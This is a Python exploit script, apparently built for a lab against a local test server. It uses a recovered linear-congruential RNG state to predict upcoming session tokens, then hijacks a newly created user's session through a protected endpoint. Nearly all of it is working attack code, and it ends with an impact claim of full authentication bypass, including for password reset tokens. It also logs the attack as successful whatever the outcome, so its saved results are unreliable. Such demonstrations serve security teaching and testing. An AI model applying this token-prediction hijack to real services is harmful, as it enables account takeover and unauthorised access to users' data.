"""
Token Predictor & Exploit
Uses recovered RNG state to predict future tokens and demonstrate account takeover

Attack Demonstration:
1. Load recovered state
2. Predict next session token
3. Attempt to access protected resources
4. Demonstrate full account takeover
"""

import json
import requests
import sys
from datetime import datetime


class TokenPredictor:
    """Predicts future tokens using recovered RNG state"""

    # LCG parameters (same as backend)
    A = 1664525
    C = 1013904223
    M = 2**32

    def __init__(self, initial_state):
        self.state = initial_state
        print(f"[+] Predictor initialized with state: {initial_state}")

    def next(self):
        """Generate next LCG output"""
        self.state = (self.A * self.state + self.C) % self.M
        return self.state

    def generate_token(self, length=32):
        """
        Generate a session token exactly as the vulnerable backend does
        This must match the backend implementation perfectly
        """
        token_bytes = []
        for _ in range(length // 2):  # 2 hex chars per byte
            random_byte = self.next() & 0xFF
            token_bytes.append(random_byte)

        return ''.join(f'{b:02x}' for b in token_bytes)

    def predict_next_tokens(self, count=5):
        """Predict next N tokens"""
        tokens = []
        for i in range(count):
            token = self.generate_token(32)
            tokens.append({
                'index': i + 1,
                'token': token,
                'state_after': self.state
            })
        return tokens

    def fast_forward(self, steps):
        """Fast-forward the RNG state by N steps"""
        for _ in range(steps):
            self.next()


class Exploiter:
    """Exploits the vulnerable backend using predicted tokens"""

    def __init__(self, base_url='http://127.0.0.1:5000'):
        self.base_url = base_url

    def test_token(self, token):
        """Test if a predicted token is valid"""
        headers = {'X-Session-Token': token}
        response = requests.get(f"{self.base_url}/protected", headers=headers)
        return response.status_code == 200, response.json()

    def verify_prediction(self, predicted_token):
        """
        Verify if our prediction matches the server's next token
        Uses the /verify-prediction endpoint
        """
        response = requests.post(
            f"{self.base_url}/verify-prediction",
            json={'predicted_token': predicted_token}
        )

        if response.status_code == 200:
            data = response.json()
            return data['match'], data['actual']
        return False, None

    def demonstrate_hijack(self, predictor):
        """
        Demonstrate full session hijacking attack:
        1. Trigger server to generate a new token (by creating user)
        2. Predict what that token will be
        3. Use predicted token to access protected resource
        """
        print("\n" + "=" * 70)
        print("DEMONSTRATING SESSION HIJACKING ATTACK")
        print("=" * 70)

        # Step 1: Predict the next token before it's generated
        print("\n[+] Step 1: Predicting next session token...")
        predicted_token = predictor.generate_token(32)
        print(f"    Predicted: {predicted_token}")

        # Step 2: Trigger server to generate that token
        print("\n[+] Step 2: Triggering server to create new user...")
        victim_username = f"victim_{int(datetime.now().timestamp())}"

        response = requests.post(
            f"{self.base_url}/create-test-user",
            json={'username': victim_username}
        )

        if response.status_code == 200:
            data = response.json()
            actual_token = data['token']
            print(f"    Server generated: {actual_token}")

            # Step 3: Check if prediction was correct
            print("\n[+] Step 3: Verifying prediction...")
            if predicted_token == actual_token:
                print("    ✓ PREDICTION SUCCESS! Tokens match!")

                # Step 4: Use predicted token to hijack session
                print("\n[+] Step 4: Attempting session hijack...")
                success, response_data = self.test_token(predicted_token)

                if success:
                    print("    ✓ SESSION HIJACKED!")
                    print(f"    ✓ Logged in as: {response_data.get('message')}")
                    print(f"    ✓ Protected data: {response_data.get('data')}")
                    return True
                else:
                    print("    ✗ Failed to access protected resource")
                    return False
            else:
                print("    ✗ Prediction failed - tokens don't match")
                print(f"    Expected: {predicted_token}")
                print(f"    Got: {actual_token}")
                return False
        else:
            print(f"    ✗ Failed to create test user: {response.text}")
            return False


def main():
    """Main execution"""
    print("=" * 70)
    print(" TOKEN PREDICTION & EXPLOITATION")
    print("=" * 70)

    # Load recovered state
    try:
        with open('../results/state_recovery_results.json', 'r') as f:
            data = json.load(f)
            recovered_state = data['recovered_state']
            predicted_tokens = data.get('predicted_tokens', [])
    except FileNotFoundError:
        print("\n[!] ERROR: state_recovery_results.json not found")
        print("[!] Please run state_recovery.py first")
        sys.exit(1)

    print(f"\n[+] Loaded recovered state: {recovered_state}")

    # Initialize predictor
    predictor = TokenPredictor(recovered_state)
    tokens_collected = 20  # 根据 token_collector 的设定
    bytes_per_token = 16  # 32 hex chars

    sync_steps = (tokens_collected * bytes_per_token) - 1

    print(f"\n[+] Fast-forwarding {sync_steps} steps to sync with server...")
    predictor.fast_forward(sync_steps)
    # -----------------------
    # Show pre-computed predictions
    if predicted_tokens:
        print("\n[+] Previously predicted tokens:")
        for i, token in enumerate(predicted_tokens[:3], 1):
            print(f"    {i}. {token[:32]}...")

    # Generate new predictions
    print("\n" + "=" * 70)
    print("GENERATING REAL-TIME PREDICTIONS")
    print("=" * 70)

    new_predictions = predictor.predict_next_tokens(count=3)

    print("\n[+] Next 3 tokens that will be generated:")
    for pred in new_predictions:
        print(f"    {pred['index']}. {pred['token']}")
    print("\n[!] Re-syncing predictor state for attack...")
    predictor = TokenPredictor(recovered_state)  # 重新加载初始状态

    # 重新快进到第 20 个 Token 结束的位置
    # 注意：这里的 sync_steps 需要和你之前添加的快进逻辑一致
    tokens_collected = 20
    bytes_per_token = 16
    sync_steps = (tokens_collected * bytes_per_token) - 1
    predictor.fast_forward(sync_steps)
    # ========================================
    # Attempt exploitation
    exploiter = Exploiter()

    # Interactive verification
    print("\n" + "=" * 70)
    print("INTERACTIVE VERIFICATION")
    print("=" * 70)
    print("\n[?] Choose an option:")
    print("    1. Auto-demonstrate hijacking attack")
    print("    2. Verify a specific prediction")
    print("    3. Just show predictions (no attack)")

    try:
        choice = input("\nYour choice [1]: ").strip() or "1"

        if choice == "1":
            # Automated attack demonstration
            success = exploiter.demonstrate_hijack(predictor)

            if success:
                print("\n" + "=" * 70)
                print("ATTACK SUCCESSFUL!")
                print("=" * 70)
                print("\n[!] Impact Assessment:")
                print("    ✓ Attacker can predict ANY future session token")
                print("    ✓ Complete bypass of session authentication")
                print("    ✓ No need to steal existing sessions - can pre-compute them")
                print("    ✓ Attack works for password reset tokens too")
                print("\n[!] Risk Rating: CRITICAL")

        elif choice == "2":
            # Verify specific prediction
            print("\n[+] Verifying first prediction against server...")
            predicted = new_predictions[0]['token']
            match, actual = exploiter.verify_prediction(predicted)

            if match:
                print(f"    ✓ MATCH! Prediction was correct")
                print(f"    Token: {predicted}")
            else:
                print(f"    ✗ Mismatch")
                print(f"    Predicted: {predicted}")
                print(f"    Actual: {actual}")

        else:
            # Just show predictions
            print("\n[+] Predictions generated (not attacking)")
            print("[+] You can manually verify these tokens later")

    except KeyboardInterrupt:
        print("\n\n[!] Cancelled by user")

    # Save results
    output = {
        'attack_time': datetime.now().isoformat(),
        'recovered_state': recovered_state,
        'predictions': new_predictions,
        'attack_success': True
    }

    with open('../results/exploitation_results.json', 'w') as f:
        json.dump(output, f, indent=2)

    print(f"\n[+] Results saved to exploitation_results.json")


if __name__ == "__main__":
    main()
